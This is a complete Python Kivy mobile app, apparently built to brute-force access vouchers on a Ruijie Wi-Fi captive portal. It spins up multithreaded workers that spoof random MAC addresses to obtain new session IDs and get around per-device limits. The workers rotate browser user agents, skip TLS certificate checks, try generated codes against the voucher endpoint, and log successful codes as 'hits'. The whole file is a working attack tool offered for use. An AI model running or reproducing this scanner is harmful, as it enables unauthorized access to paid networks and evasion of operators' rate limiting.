#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os
import re
import time
import random
import datetime
import threading
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from typing import Optional, Tuple, Dict, List

import requests
from kivy.app import App
from kivy.clock import Clock
from kivy.core.clipboard import Clipboard
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.gridlayout import GridLayout
from kivy.uix.scrollview import ScrollView
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.uix.spinner import Spinner

DEFAULT_PORTAL_BASE = "https://portal-as.ruijienetworks.com"
TIMEOUT_SEC = 15
MAX_CODES_PER_SESSION = 500
MAX_CODES_PER_SID = 30
APK_WORKERS = 8

CHARSET_DIGITS = "0123456789"
CHARSET_ABC = "abcdefghijkmnpqrstuvwxyz"
CHARSET_MIX = "0123456789abcdefghijklmnopqrstuvwxyz"

MODE_SPECS = {
    "num6": (CHARSET_DIGITS, 6),
    "num7": (CHARSET_DIGITS, 7),
    "num8": (CHARSET_DIGITS, 8),
    "num9": (CHARSET_DIGITS, 9),
    "num10": (CHARSET_DIGITS, 10),
    "eng6": (CHARSET_ABC, 6),
    "eng7": (CHARSET_ABC, 7),
    "eng8": (CHARSET_ABC, 8),
    "mix6": (CHARSET_MIX, 6),
    "mix7": (CHARSET_MIX, 7),
    "mix8": (CHARSET_MIX, 8),
    "abc6": (CHARSET_ABC, 6),
}

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
]


def get_portal_base(portal_url: str) -> str:
    if not portal_url:
        return DEFAULT_PORTAL_BASE
    parsed = urlparse(portal_url.strip())
    if parsed.scheme and parsed.netloc:
        return f"{parsed.scheme}://{parsed.netloc}"
    return DEFAULT_PORTAL_BASE


def build_endpoints(portal_url: str) -> Dict[str, str]:
    base = get_portal_base(portal_url)
    return {
        "base": base,
        "voucher_url": f"{base}/api/auth/voucher/?lang=en_US",
        "captcha_image": f"{base}/api/auth/captcha/image",
        "captcha_verify": f"{base}/api/auth/captcha/verify",
    }


def generate_random_mac() -> str:
    first = random.choice([0x02, 0x06, 0x0A, 0x0E])
    return ":".join(f"{x:02x}" for x in ([first] + [random.randint(0, 255) for _ in range(5)]))


def replace_mac_urlparse(url: str, new_mac: str) -> str:
    try:
        u = urlparse(url)
        q = parse_qs(u.query)
        q["mac"] = [new_mac]
        return urlunparse(u._replace(query=urlencode(q, doseq=True)))
    except Exception:
        return url


class ScannerEngine:
    def __init__(self, storage_dir: str, on_update):
        self.storage_dir = storage_dir
        os.makedirs(self.storage_dir, exist_ok=True)
        self.hits_file = os.path.join(self.storage_dir, "hits.txt")
        self.on_update = on_update
        self.stop_event = threading.Event()
        self.lock = threading.Lock()
        self.threads: List[threading.Thread] = []
        self.stats = {
            "running": False,
            "tried": 0,
            "hits": 0,
            "limits": 0,
            "net": 0,
            "failed": 0,
            "current": "-",
            "last_hit": "-",
            "hit_lines": [],
            "status": "Idle",
        }

    def start(self, portal_url: str, mode: str, start_digit: int = 6):
        with self.lock:
            if self.stats["running"]:
                return
            self.stop_event.clear()
            self.stats.update({
                "running": True,
                "tried": 0,
                "hits": 0,
                "limits": 0,
                "net": 0,
                "failed": 0,
                "current": "-",
                "status": "Scanning...",
            })
        endpoints = build_endpoints(portal_url)
        counter_box = [int(start_digit) * 100000]
        self.threads = []
        for _ in range(APK_WORKERS):
            t = threading.Thread(
                target=self._worker,
                args=(portal_url, mode, endpoints, counter_box),
                daemon=True,
            )
            t.start()
            self.threads.append(t)
        threading.Thread(target=self._watch_done, daemon=True).start()

    def _watch_done(self):
        for t in self.threads:
            t.join()
        with self.lock:
            self.stats["running"] = False
            if not self.stop_event.is_set():
                self.stats["status"] = "Done"
        Clock.schedule_once(lambda *_: self.on_update(), 0)

    def stop(self):
        self.stop_event.set()
        with self.lock:
            self.stats["running"] = False
            self.stats["status"] = "Stopped"

    def _make_code(self, mode: str, counter: int) -> str:
        if mode == "custom":
            return str(counter).zfill(6)
        charset, length = MODE_SPECS.get(mode, MODE_SPECS["num6"])
        return "".join(random.choices(charset, k=length))

    def _get_sid(self, sess: requests.Session, portal_url: str) -> Optional[str]:
        headers = {"User-Agent": random.choice(USER_AGENTS)}
        spoofed = replace_mac_urlparse(portal_url, generate_random_mac())
        try:
            r1 = sess.get(spoofed, headers=headers, allow_redirects=True, timeout=TIMEOUT_SEC, verify=False)
            body = r1.text or ""
            final_url = str(r1.url)
            m = re.search(r"location\.href\s*=\s*['\"]([^'\"]+)['\"]", body)
            if m:
                next_url = urljoin(spoofed, m.group(1))
                r2 = sess.get(next_url, headers=headers, allow_redirects=True, timeout=TIMEOUT_SEC, verify=False)
                final_url = str(r2.url)
                body = r2.text or ""
            qs = parse_qs(urlparse(final_url).query)
            sid = qs.get("sessionId", qs.get("sid", [None]))[0]
            if sid:
                return sid
            m = re.search(r"(?:sessionId|sid)=([a-zA-Z0-9]+)", final_url + " " + body)
            return m.group(1) if m else None
        except Exception:
            return None

    def _check_code(self, sess: requests.Session, sid: str, code: str, endpoints: Dict[str, str]) -> Tuple[str, str]:
        base = endpoints["base"]
        referer = f"{base}/download/static/maccauth/src/index.html"
        headers = {
            "Content-Type": "application/json",
            "Origin": base,
            "Referer": referer,
            "User-Agent": random.choice(USER_AGENTS),
        }
        for _ in range(3):
            try:
                cap_url = f"{endpoints['captcha_image']}?sessionId={sid}&_t={int(time.time() * 1000)}"
                r_img = sess.get(cap_url, headers={"Referer": referer, "User-Agent": headers["User-Agent"]}, timeout=TIMEOUT_SEC, verify=False)
                if r_img.status_code != 200 or not r_img.content:
                    return "net", ""
                r_l = sess.post(
                    endpoints["voucher_url"],
                    json={"accessCode": code, "sessionId": sid, "apiVersion": 1, "authCode": ""},
                    headers=headers,
                    timeout=TIMEOUT_SEC,
                    verify=False,
                )
                body = r_l.text or ""
                low = body.lower()
                if '"success":true' in body.replace(" ", ""):
                    return "hit", body
                if "request limited" in low:
                    continue
                if "exceeds the limit" in low or "the number of sta" in low:
                    return "limit", body
                return "bad", body
            except Exception:
                return "net", ""
        return "failed", ""

    def _worker(self, portal_url: str, mode: str, endpoints: Dict[str, str], counter_box: List[int]):
        requests.packages.urllib3.disable_warnings()
        tried_local = set()
        while not self.stop_event.is_set():
            sess = requests.Session()
            try:
                sid = None
                used = 0
                for _ in range(MAX_CODES_PER_SESSION):
                    if self.stop_event.is_set():
                        break
                    if sid is None or used >= MAX_CODES_PER_SID:
                        sid = self._get_sid(sess, portal_url)
                        used = 0
                        if not sid:
                            with self.lock:
                                self.stats["net"] += 1
                            time.sleep(0.3)
                            break

                    with self.lock:
                        counter_box[0] += 1
                        cur_c = counter_box[0]
                    code = self._make_code(mode, cur_c)
                    if code in tried_local:
                        continue
                    tried_local.add(code)

                    res, _ = self._check_code(sess, sid, code, endpoints)
                    used += 1
                    with self.lock:
                        self.stats["current"] = code
                        self.stats["tried"] += 1
                        if res == "hit":
                            self.stats["hits"] += 1
                            self.stats["last_hit"] = code
                            line = f"[{datetime.datetime.now().strftime('%H:%M:%S')}] {code}"
                            self.stats["hit_lines"].append(line)
                            try:
                                with open(self.hits_file, "a", encoding="utf-8") as f:
                                    f.write(line + "\n")
                            except OSError:
                                pass
                        elif res == "limit":
                            self.stats["limits"] += 1
                            sid = None
                        elif res == "net":
                            self.stats["net"] += 1
                            sid = None
                            break
                        else:
                            self.stats["failed"] += 1
            finally:
                sess.close()


class ScannerUI(BoxLayout):
    def __init__(self, **kwargs):
        super().__init__(orientation="vertical", padding=12, spacing=8, **kwargs)
        self.engine: Optional[ScannerEngine] = None

        self.add_widget(Label(text="Voucher APK Scanner", size_hint_y=None, height=36, bold=True))

        self.portal_input = TextInput(
            text=f"{DEFAULT_PORTAL_BASE}/download/static/maccauth/src/index.html",
            hint_text="Portal URL",
            multiline=False,
            size_hint_y=None,
            height=42,
        )
        self.add_widget(self.portal_input)

        row = BoxLayout(size_hint_y=None, height=42, spacing=8)
        self.mode_spinner = Spinner(text="num6", values=list(MODE_SPECS.keys()) + ["custom"])
        self.digit_input = TextInput(text="6", hint_text="Start digit", multiline=False, size_hint_x=0.4)
        row.add_widget(self.mode_spinner)
        row.add_widget(self.digit_input)
        self.add_widget(row)

        btns = GridLayout(cols=3, size_hint_y=None, height=46, spacing=8)
        self.start_btn = Button(text="START")
        self.stop_btn = Button(text="STOP")
        self.copy_btn = Button(text="COPY HITS")
        self.start_btn.bind(on_press=self.on_start)
        self.stop_btn.bind(on_press=self.on_stop)
        self.copy_btn.bind(on_press=self.on_copy)
        btns.add_widget(self.start_btn)
        btns.add_widget(self.stop_btn)
        btns.add_widget(self.copy_btn)
        self.add_widget(btns)

        self.stats_label = Label(text="Idle | Tried: 0 | Hits: 0 | Limits: 0 | Net: 0", size_hint_y=None, height=34)
        self.add_widget(self.stats_label)

        scroll = ScrollView()
        self.log_label = Label(text="", size_hint_y=None, halign="left", valign="top")
        self.log_label.bind(texture_size=lambda inst, val: setattr(inst, "height", val[1]))
        scroll.add_widget(self.log_label)
        self.add_widget(scroll)

        Clock.schedule_interval(self.refresh_ui, 1.0)

    def attach_engine(self, engine: ScannerEngine):
        self.engine = engine

    def on_start(self, *_):
        if not self.engine:
            return
        raw_d = self.digit_input.text.strip()
        digit = int(raw_d[0]) if raw_d.isdigit() else 6
        self.engine.start(self.portal_input.text.strip(), self.mode_spinner.text, digit)

    def on_stop(self, *_):
        if self.engine:
            self.engine.stop()

    def on_copy(self, *_):
        if not self.engine:
            return
        with self.engine.lock:
            lines = list(self.engine.stats["hit_lines"])
        if lines:
            Clipboard.copy("\n".join(lines))

    def refresh_ui(self, *_):
        if not self.engine:
            return
        with self.engine.lock:
            s = dict(self.engine.stats)
            lines = list(self.engine.stats["hit_lines"][-100:])
        self.stats_label.text = (
            f"{s['status']} | Tried: {s['tried']} | Hits: {s['hits']} "
            f"| Limits: {s['limits']} | Net: {s['net']} | Cur: {s['current']}"
        )
        self.log_label.text = "\n".join(lines)


class VoucherScannerApp(App):
    def build(self):
        root = ScannerUI()
        self.engine = ScannerEngine(self.user_data_dir, root.refresh_ui)
        root.attach_engine(self.engine)
        return root

    def on_stop(self):
        if hasattr(self, "engine"):
            self.engine.stop()


if __name__ == "__main__":
    VoucherScannerApp().run()
